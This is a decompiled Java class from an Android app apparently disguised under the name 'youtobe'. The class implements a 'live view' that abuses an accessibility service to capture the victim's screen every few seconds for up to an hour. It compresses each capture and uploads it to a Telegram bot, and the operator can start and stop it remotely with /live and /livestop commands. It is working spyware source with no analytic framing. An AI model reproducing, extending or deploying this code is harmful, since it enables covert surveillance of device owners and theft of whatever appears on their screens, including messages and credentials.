package com.youtobe.app;

import android.content.Context;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import java.io.ByteArrayOutputStream;
import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.Locale;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;

/* JADX INFO: loaded from: classes.dex */
public final class LiveView {
    private static final long MAX_DURATION = 3600000;
    private static final int MAX_FRAMES = 600;
    private static volatile long endAt = 0;
    private static volatile int errors = 0;
    private static volatile int frames = 0;
    private static volatile long intervalMs = 2000;
    private static volatile boolean running;
    private static Thread thread;

    private LiveView() {
    }

    public static boolean isRunning() {
        return running;
    }

    public static String status() {
        if (!running) {
            return "OFF";
        }
        return "🔴 ON · " + (intervalMs / 1000) + "s · " + frames + " frame";
    }

    public static int frameCount() {
        return frames;
    }

    public static boolean start(Context context, long j, long j2) {
        if (running || !MyAccessibilityService.isRunning()) {
            return false;
        }
        final Context applicationContext = context.getApplicationContext();
        running = true;
        intervalMs = Math.max(1000L, Math.min(j, 10000L));
        long jMin = MAX_DURATION;
        if (j2 > 0) {
            jMin = Math.min(j2, MAX_DURATION);
        }
        endAt = System.currentTimeMillis() + jMin;
        frames = 0;
        errors = 0;
        Thread thread2 = new Thread(new Runnable() { // from class: com.youtobe.app.LiveView.1
            @Override // java.lang.Runnable
            public final void run() {
                LiveView.loop(applicationContext);
            }
        }, "LiveView");
        thread = thread2;
        thread2.setDaemon(true);
        thread.start();
        RecLog.d("LiveView start interval=" + intervalMs + " dur=" + jMin);
        return true;
    }

    public static void stop() {
        running = false;
        try {
            Thread thread2 = thread;
            if (thread2 != null) {
                thread2.interrupt();
            }
        } catch (Throwable unused) {
        }
        thread = null;
    }

    /* JADX INFO: Access modifiers changed from: private */
    /* JADX WARN: Code duplicated, block: B:40:0x0102  */
    public static void loop(Context context) {
        boolean z;
        StringBuilder sb;
        char c;
        TelegramBot telegramBot = new TelegramBot();
        boolean z2 = false;
        z2 = false;
        try {
            telegramBot.sendMessage("🔴 LIVE VIEW shuru ✅\n━━━━━━━━━━━━━\n⏱ Prottek " + (intervalMs / 1000) + " second e ekta screen\n⌛ " + humanDur(endAt - System.currentTimeMillis()) + " por nijei bondho\n⚠️ Data kharoch hobe (photo upload)\n⏹ Bondho korte: /livestop");
            long jCurrentTimeMillis = 0L;
            while (true) {
                try {
                    if (running) {
                        c = 1;
                        if (System.currentTimeMillis() < endAt && frames < MAX_FRAMES) {
                            if (errors >= 8) {
                                telegramBot.sendMessage("❌ Live view bondho — screenshot pawa jacche na\n♿ Accessibility ON ache kina dekhen");
                            } else {
                                byte[] bArrShotSync = shotSync(6000L);
                                if (bArrShotSync == null) {
                                    errors++;
                                    z = z2 ? 1 : 0;
                                } else {
                                    errors = z2 ? 1 : 0;
                                    byte[] bArrShrink = shrink(bArrShotSync, 900, 55);
                                    if (bArrShrink != null) {
                                        bArrShotSync = bArrShrink;
                                    }
                                    StringBuilder sb2 = new StringBuilder();
                                    sb2.append("🔴 LIVE ");
                                    z = z2 ? 1 : 0;
                                    sb2.append(new SimpleDateFormat("hh:mm:ss a", Locale.US).format(new Date()));
                                    sb2.append("  ·  #");
                                    sb2.append(frames + 1);
                                    if (telegramBot.sendPhoto(sb2.toString(), bArrShotSync, "live_" + frames + ".jpg") != null) {
                                        frames++;
                                    }
                                }
                                try {
                                    long jCurrentTimeMillis2 = intervalMs - (System.currentTimeMillis() - jCurrentTimeMillis);
                                    if (jCurrentTimeMillis2 > 0) {
                                        try {
                                            Thread.sleep(jCurrentTimeMillis2);
                                        } catch (InterruptedException unused) {
                                        }
                                    }
                                    jCurrentTimeMillis = System.currentTimeMillis();
                                    z2 = z ? 1 : 0;
                                } catch (Throwable th) {
                                    th = th;
                                    try {
                                        RecLog.d("LiveView loop: " + th);
                                        running = z;
                                        try {
                                            telegramBot.sendMessage("⏹ LIVE VIEW bondho\n📸 " + frames + " ta frame pathano holo\nAbar: /live");
                                        } catch (Throwable unused2) {
                                        }
                                        sb = new StringBuilder("LiveView stop frames=");
                                        sb.append(frames);
                                        String string = sb.toString();
                                        return;
                                    } finally {
                                        running = z;
                                        try {
                                            telegramBot.sendMessage("⏹ LIVE VIEW bondho\n📸 " + frames + " ta frame pathano holo\nAbar: /live");
                                        } catch (Throwable unused3) {
                                        }
                                        RecLog.d("LiveView stop frames=" + frames);
                                    }
                                }
                            }
                            c = z ? 1 : 0;
                        } else {
                            z = z2 ? 1 : 0;
                        }
                        running = z;
                        StringBuilder sb3 = new StringBuilder();
                        sb3.append("⏹ LIVE VIEW bondho");
                        sb3.append(c != 0 ? " (somoy shesh)" : "");
                        sb3.append("\n📸 ");
                        sb3.append(frames);
                        sb3.append(" ta frame pathano holo\nAbar: /live");
                        telegramBot.sendMessage(sb3.toString());
                        sb = new StringBuilder("LiveView stop frames=");
                        sb.append(frames);
                        String string2 = sb.toString();
                        return;
                    }
                    StringBuilder sb4 = new StringBuilder();
                    sb4.append("⏹ LIVE VIEW bondho");
                    sb4.append(c != 0 ? " (somoy shesh)" : "");
                    sb4.append("\n📸 ");
                    sb4.append(frames);
                    sb4.append(" ta frame pathano holo\nAbar: /live");
                    telegramBot.sendMessage(sb4.toString());
                } catch (Throwable unused4) {
                }
                z = z2 ? 1 : 0;
                c = z ? 1 : 0;
                running = z;
                sb = new StringBuilder("LiveView stop frames=");
                sb.append(frames);
                String string3 = sb.toString();
                return;
            }
        } catch (Throwable th2) {
            th = th2;
            z = z2;
        }
    }

    private static byte[] shotSync(long j) {
        try {
            final CountDownLatch countDownLatch = new CountDownLatch(1);
            final byte[][] bArr = new byte[1][];
            MyAccessibilityService.takeScreenshot(new MyAccessibilityService.ShotCb() { // from class: com.youtobe.app.LiveView.0
                @Override // com.youtobe.app.MyAccessibilityService.ShotCb
                public final void done(byte[] bArr2, String str) {
                    LiveView.lambda$shotSync$1(bArr, countDownLatch, bArr2, str);
                }
            });
            if (countDownLatch.await(j, TimeUnit.MILLISECONDS)) {
                return bArr[0];
            }
            return null;
        } catch (Throwable unused) {
            return null;
        }
    }

    static /* synthetic */ void lambda$shotSync$1(byte[][] bArr, CountDownLatch countDownLatch, byte[] bArr2, String str) {
        bArr[0] = bArr2;
        countDownLatch.countDown();
    }

    private static byte[] shrink(byte[] bArr, int i, int i2) {
        try {
            Bitmap bitmapDecodeByteArray = BitmapFactory.decodeByteArray(bArr, 0, bArr.length);
            if (bitmapDecodeByteArray == null) {
                return bArr;
            }
            int width = bitmapDecodeByteArray.getWidth();
            int height = bitmapDecodeByteArray.getHeight();
            if (width > i) {
                Bitmap bitmapCreateScaledBitmap = Bitmap.createScaledBitmap(bitmapDecodeByteArray, i, Math.max(1, (int) (height * (i / width))), true);
                if (bitmapCreateScaledBitmap != bitmapDecodeByteArray) {
                    bitmapDecodeByteArray.recycle();
                }
                bitmapDecodeByteArray = bitmapCreateScaledBitmap;
            }
            ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
            bitmapDecodeByteArray.compress(Bitmap.CompressFormat.JPEG, i2, byteArrayOutputStream);
            bitmapDecodeByteArray.recycle();
            return byteArrayOutputStream.toByteArray();
        } catch (Throwable unused) {
            return bArr;
        }
    }

    private static String humanDur(long j) {
        long jMax = Math.max(0L, j / 1000);
        if (jMax < 60) {
            return jMax + "s";
        }
        long j2 = jMax % 60;
        if (j2 == 0) {
            return (jMax / 60) + "m";
        }
        return (jMax / 60) + "m " + j2 + "s";
    }
}
